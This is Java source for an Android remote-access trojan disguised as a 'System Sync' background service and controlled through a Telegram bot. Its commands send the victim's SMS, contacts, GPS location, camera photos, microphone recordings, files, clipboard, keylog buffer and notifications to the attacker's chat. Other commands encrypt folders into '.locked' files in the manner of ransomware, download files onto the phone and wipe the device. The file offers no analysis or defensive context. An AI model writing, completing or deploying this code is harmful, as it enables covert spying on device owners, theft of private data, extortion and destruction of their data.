package com.sys.sync;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.security.SecureRandom;
import java.util.Locale;
import java.util.concurrent.TimeUnit;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import okhttp3.*;

public class BotService extends Service {
    private Thread worker;
    private volatile boolean running = true;
    private long offset = 0;
    private OkHttpClient http;
    private String defaultTarget = null;
    private String encryptKey = null;

    @Override
    public void onCreate() {
        super.onCreate();
        
        // Foreground Service Setup
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel channel = new NotificationChannel("sys", "System Sync", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
            Notification notif = new Notification.Builder(this, "sys")
                    .setContentTitle("System Sync")
                    .setContentText("Running in background")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .build();
            startForeground(1, notif);
        }

        http = new OkHttpClient.Builder()
                .connectTimeout(30, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .build();
                
        worker = new Thread(this::loop, "tg-loop");
        worker.start();
    }

    private void loop() {
        while (running) {
            try {
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates")
                        .newBuilder().addQueryParameter("offset", String.valueOf(offset)).addQueryParameter("timeout", "10").build();
                Request req = new Request.Builder().url(url).build();
                
                try (Response r = http.newCall(req).execute()) {
                    if (r.body() != null) {
                        JSONObject j = new JSONObject(r.body().string());
                        JSONArray result = j.optJSONArray("result");
                        if (result != null) {
                            for (int i = 0; i < result.length(); i++) {
                                JSONObject update = result.getJSONObject(i);
                                offset = update.getLong("update_id") + 1;
                                
                                JSONObject msg = update.optJSONObject("message");
                                if (msg != null) {
                                    String chatId = msg.getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) handleCmd(msg.optString("text", "").trim(), null, msg);
                                }
                                
                                JSONObject callback = update.optJSONObject("callback_query");
                                if (callback != null) {
                                    String cbId = callback.getString("id");
                                    String data = callback.optString("data");
                                    String chatId = callback.getJSONObject("message").getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        handleCmd("", data, null);
                                        answerCallback(cbId, "Selected");
                                    }
                                }
                            }
                        }
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void handleCmd(String cmd, String callbackData, JSONObject msg) throws IOException {
        String myId = DeviceId.get(this);

        if (callbackData != null && callbackData.startsWith("use:")) {
            String selectedId = callbackData.substring(4);
            if (selectedId.equals("all")) { defaultTarget = null; sendMsg("Target: All"); } 
            else { defaultTarget = selectedId; sendMsg("Target: " + selectedId); }
            return;
        }

        if (cmd.equals("/devices")) { showDevices(); return; }
        if (defaultTarget != null && !defaultTarget.equals(myId)) return;

        // --- COMMANDS ---
        if (cmd.equals("/start") || cmd.equals("/help")) {
            sendMsg("God Mode Active.\nID: " + myId + "\n\nCommands:\n/sms\n/contacts\n/loc\n/cam_front\n/cam_back\n/mic\n/ls\n/get\n/clip\n/keylog\n/notif\n/uninstall\n/encrypt\n/decrypt\n/wipe");
        } else if (cmd.equals("/sms")) {
            sendMsg(getSms());
        } else if (cmd.equals("/contacts")) {
            sendContactsAsFile();
        } else if (cmd.equals("/loc")) {
            sendLocation();
        } else if (cmd.equals("/cam_front")) {
            takePhoto(true);
        } else if (cmd.equals("/cam_back")) {
            takePhoto(false);
        } else if (cmd.equals("/mic")) {
            recordMic();
        } else if (cmd.startsWith("/ls ")) {
            listDir(cmd.substring(4).trim());
        } else if (cmd.startsWith("/get ")) {
            getFile(cmd.substring(5).trim());
        } else if (cmd.equals("/clip")) {
            getClipboard();
        } else if (cmd.equals("/keylog")) {
            getKeylog();
        } else if (cmd.equals("/notif")) {
            getNotif();
        } else if (cmd.startsWith("/uninstall ")) {
            uninstallApp(cmd.substring(11).trim());
        } else if (cmd.startsWith("/encrypt ")) {
            encryptDir(cmd.substring(9).trim());
        } else if (cmd.startsWith("/decrypt ")) {
            decryptDir(cmd.substring(9).trim());
        } else if (cmd.equals("/wipe")) {
            wipeDevice();
        } else if (msg != null && msg.has("document")) {
            try { downloadFileToPhone(msg.getJSONObject("document")); } catch (Exception ignored) {}
        }
    }

    private void getKeylog() throws IOException {
        String data = getSharedPreferences("keylog", MODE_PRIVATE).getString("buffer", "Empty");
        sendMsg(data);
    }

    private void getNotif() throws IOException {
        String data = getSharedPreferences("notif", MODE_PRIVATE).getString("buffer", "Empty");
        sendMsg(data);
    }

    private void getClipboard() throws IOException {
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
            ClipData.Item item = cm.getPrimaryClip().getItemAt(0);
            sendMsg("Clipboard: " + item.coerceToText(this));
        } else sendMsg("Clipboard Empty");
    }

    private void uninstallApp(String pkg) {
        try {
            Intent intent = new Intent(Intent.ACTION_DELETE);
            intent.setData(Uri.parse("package:" + pkg));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
            sendMsg("Uninstall prompt opened for " + pkg);
        } catch (Exception e) {}
    }

    private void encryptDir(String path) {
        File dir = new File(path);
        if (!dir.exists() || !dir.isDirectory()) { try { sendMsg("Dir not found."); } catch (Exception e) {} return; }
        byte[] keyBytes = new byte[32]; new SecureRandom().nextBytes(keyBytes);
        encryptKey = android.util.Base64.encodeToString(keyBytes, android.util.Base64.NO_WRAP);
        try { sendMsg("Encrypting...\nKEY: " + encryptKey); } catch (Exception e) {}
        SecretKeySpec key = new SecretKeySpec(keyBytes, "AES");
        File[] files = dir.listFiles();
        int count = 0;
        if (files != null) {
            for (File f : files) {
                if (f.isFile() && !f.getName().endsWith(".locked")) {
                    try {
                        byte[] data = new byte[(int) f.length()];
                        FileInputStream fis = new FileInputStream(f); fis.read(data); fis.close();
                        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
                        cipher.init(Cipher.ENCRYPT_MODE, key);
                        byte[] enc = cipher.doFinal(data);
                        FileOutputStream fos = new FileOutputStream(f); fos.write(enc); fos.close();
                        f.renameTo(new File(f.getParent(), f.getName() + ".locked"));
                        count++;
                    } catch (Exception e) {}
                }
            }
        }
        try { sendMsg("Encrypted " + count + " files."); } catch (Exception e) {}
    }

    private void decryptDir(String path) {
        if (encryptKey == null) { try { sendMsg("No key."); } catch (Exception e) {} return; }
        File dir = new File(path); File[] files = dir.listFiles();
        int count = 0;
        if (files != null) {
            byte[] keyBytes = android.util.Base64.decode(encryptKey, android.util.Base64.NO_WRAP);
            SecretKeySpec key = new SecretKeySpec(keyBytes, "AES");
            for (File f : files) {
                if (f.isFile() && f.getName().endsWith(".locked")) {
                    try {
                        byte[] data = new byte[(int) f.length()];
                        FileInputStream fis = new FileInputStream(f); fis.read(data); fis.close();
                        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
                        cipher.init(Cipher.DECRYPT_MODE, key);
                        byte[] dec = cipher.doFinal(data);
                        FileOutputStream fos = new FileOutputStream(f); fos.write(dec); fos.close();
                        f.renameTo(new File(f.getParent(), f.getName().replace(".locked", "")));
                        count++;
                    } catch (Exception e) {}
                }
            }
        }
        try { sendMsg("Decrypted " + count + " files."); } catch (Exception e) {}
    }

    private void recordMic() {
        try {
            File audioFile = new File(getCacheDir(), "mic.3gp");
            MediaRecorder recorder = new MediaRecorder();
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            recorder.setOutputFile(audioFile.getAbsolutePath());
            recorder.prepare(); recorder.start();
            sendMsg("Recording 10s..."); Thread.sleep(10000); 
            recorder.stop(); recorder.release();
            byte[] data = new byte[(int) audioFile.length()];
            try (FileInputStream fis = new FileInputStream(audioFile)) { fis.read(data); }
            sendDocument(data, "mic.3gp");
        } catch (Exception e) {}
    }

    private void wipeDevice() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm.isAdminActive(new ComponentName(this, DeviceAdmin.class))) dpm.wipeData(0);
        } catch (Exception e) {}
    }

    private void showDevices() {
        try {
            JSONArray rows = new JSONArray(); JSONArray row1 = new JSONArray();
            JSONObject allBtn = new JSONObject(); allBtn.put("text", "All Devices"); allBtn.put("callback_data", "use:all"); row1.put(allBtn); rows.put(row1);
            JSONArray row2 = new JSONArray(); JSONObject thisBtn = new JSONObject(); thisBtn.put("text", "This Phone"); thisBtn.put("callback_data", "use:" + DeviceId.get(this)); row2.put(thisBtn); rows.put(row2);
            JSONObject kb = new JSONObject(); kb.put("inline_keyboard", rows);
            sendMsgWithKeyboard("Target: " + (defaultTarget == null ? "All" : defaultTarget), kb.toString());
        } catch (Exception e) {}
    }

    private void takePhoto(boolean front) {
        CamCapture.capture(this, front, new CamCapture.Cb() {
            @Override public void ok(byte[] jpeg) { new Thread(() -> { try { sendPhoto(jpeg, front ? "Front" : "Back"); } catch (Exception ignored) {} }).start(); }
            @Override public void err(String e) { new Thread(() -> { try { sendMsg("Cam Err: " + e); } catch (Exception ignored) {} }).start(); }
        });
    }

    private void sendLocation() throws IOException {
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE); Location last = null;
        try { for (String p : lm.getProviders(true)) { Location l = lm.getLastKnownLocation(p); if (l != null && (last == null || l.getTime() > last.getTime())) last = l; } } catch (SecurityException ignored) {}
        if (last == null) sendMsg("No GPS."); else sendMsg(String.format(Locale.US, "Lat: %.6f\nLng: %.6f", last.getLatitude(), last.getLongitude()));
    }

    private void listDir(String path) throws IOException {
        File dir = new File(path.isEmpty() ? "/sdcard" : path);
        if (!dir.exists()) { sendMsg("Not found"); return; }
        File[] files = dir.listFiles(); if (files == null) { sendMsg("Cannot read"); return; }
        StringBuilder sb = new StringBuilder("Files in " + path + ":\n");
        for (File f : files) sb.append(f.isDirectory() ? "[DIR] " : "[FILE] ").append(f.getName()).append("\n");
        sendMsg(sb.toString());
    }

    private void getFile(String path) throws IOException {
        File f = new File(path); if (!f.exists() || !f.isFile()) { sendMsg("Not found"); return; }
        if (f.length() > 50 * 1024 * 1024) { sendMsg(">50MB"); return; }
        byte[] data = new byte[(int) f.length()]; try (FileInputStream fis = new FileInputStream(f)) { fis.read(data); }
        sendDocument(data, f.getName());
    }

    private void downloadFileToPhone(JSONObject doc) {
        new Thread(() -> {
            try {
                String fileId = doc.getString("file_id"); String fileName = doc.optString("file_name", "file.bin");
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getFile").newBuilder().addQueryParameter("file_id", fileId).build();
                Request req = new Request.Builder().url(url).build(); String filePath;
                try (Response r = http.newCall(req).execute()) { JSONObject j = new JSONObject(r.body().string()); filePath = j.getJSONObject("result").getString("file_path"); }
                Request dlReq = new Request.Builder().url("https://api.telegram.org/file/bot" + Config.BOT_TOKEN + "/" + filePath).build();
                try (Response r = http.newCall(dlReq).execute()) {
                    File out = new File("/sdcard/Download", fileName);
                    try (FileOutputStream fos = new FileOutputStream(out)) { fos.write(r.body().bytes()); }
                    sendMsg("Saved: " + out.getAbsolutePath());
                }
            } catch (Exception e) {}
        }).start();
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder("Last 5 SMS:\n");
        Cursor c = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, Telephony.Sms.DATE + " DESC");
        if (c != null) { int count = 0; while (c.moveToNext() && count < 5) { sb.append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))).append(": ").append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))).append("\n---\n"); count++; } c.close(); }
        return sb.toString();
    }

    private void sendContactsAsFile() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            int nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
            int numberIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
            while (c.moveToNext()) {
                String name = null, number = null;
                try { name = c.getString(nameIdx); } catch (Exception ignored) {}
                try { number = c.getString(numberIdx); } catch (Exception ignored) {}
                if (name != null && number != null) sb.append(name).append(" : ").append(number).append("\n");
            }
            c.close();
        }
        try { sendDocument(sb.toString().getBytes("UTF-8"), "contacts.txt"); } catch (Exception e) {}
    }

    private void sendMsg(String text) throws IOException {
        RequestBody body = new FormBody.Builder().add("chat_id", Config.CHAT_ID).add("text", text).build();
        http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build()).execute().close();
    }
    private void sendMsgWithKeyboard(String text, String keyboardJson) throws IOException {
        RequestBody body = new FormBody.Builder().add("chat_id", Config.CHAT_ID).add("text", text).add("reply_markup", keyboardJson).build();
        http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build()).execute().close();
    }
    private void answerCallback(String cbId, String text) throws IOException {
        RequestBody body = new FormBody.Builder().add("callback_query_id", cbId).add("text", text).build();
        http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/answerCallbackQuery").post(body).build()).execute().close();
    }
    private void sendDocument(byte[] data, String filename) throws IOException {
        RequestBody body = new MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", Config.CHAT_ID).addFormDataPart("document", filename, RequestBody.create(data, MediaType.parse("application/octet-stream"))).build();
        http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendDocument").post(body).build()).execute().close();
    }
    private void sendPhoto(byte[] jpeg, String caption) throws IOException {
        RequestBody body = new MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", Config.CHAT_ID).addFormDataPart("caption", caption).addFormDataPart("photo", "img.jpg", RequestBody.create(jpeg, MediaType.parse("image/jpeg"))).build();
        http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendPhoto").post(body).build()).execute().close();
    }

    @Override public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override public IBinder onBind(Intent intent) { return null; }
    @Override public void onDestroy() { running = false; super.onDestroy(); }
                    }
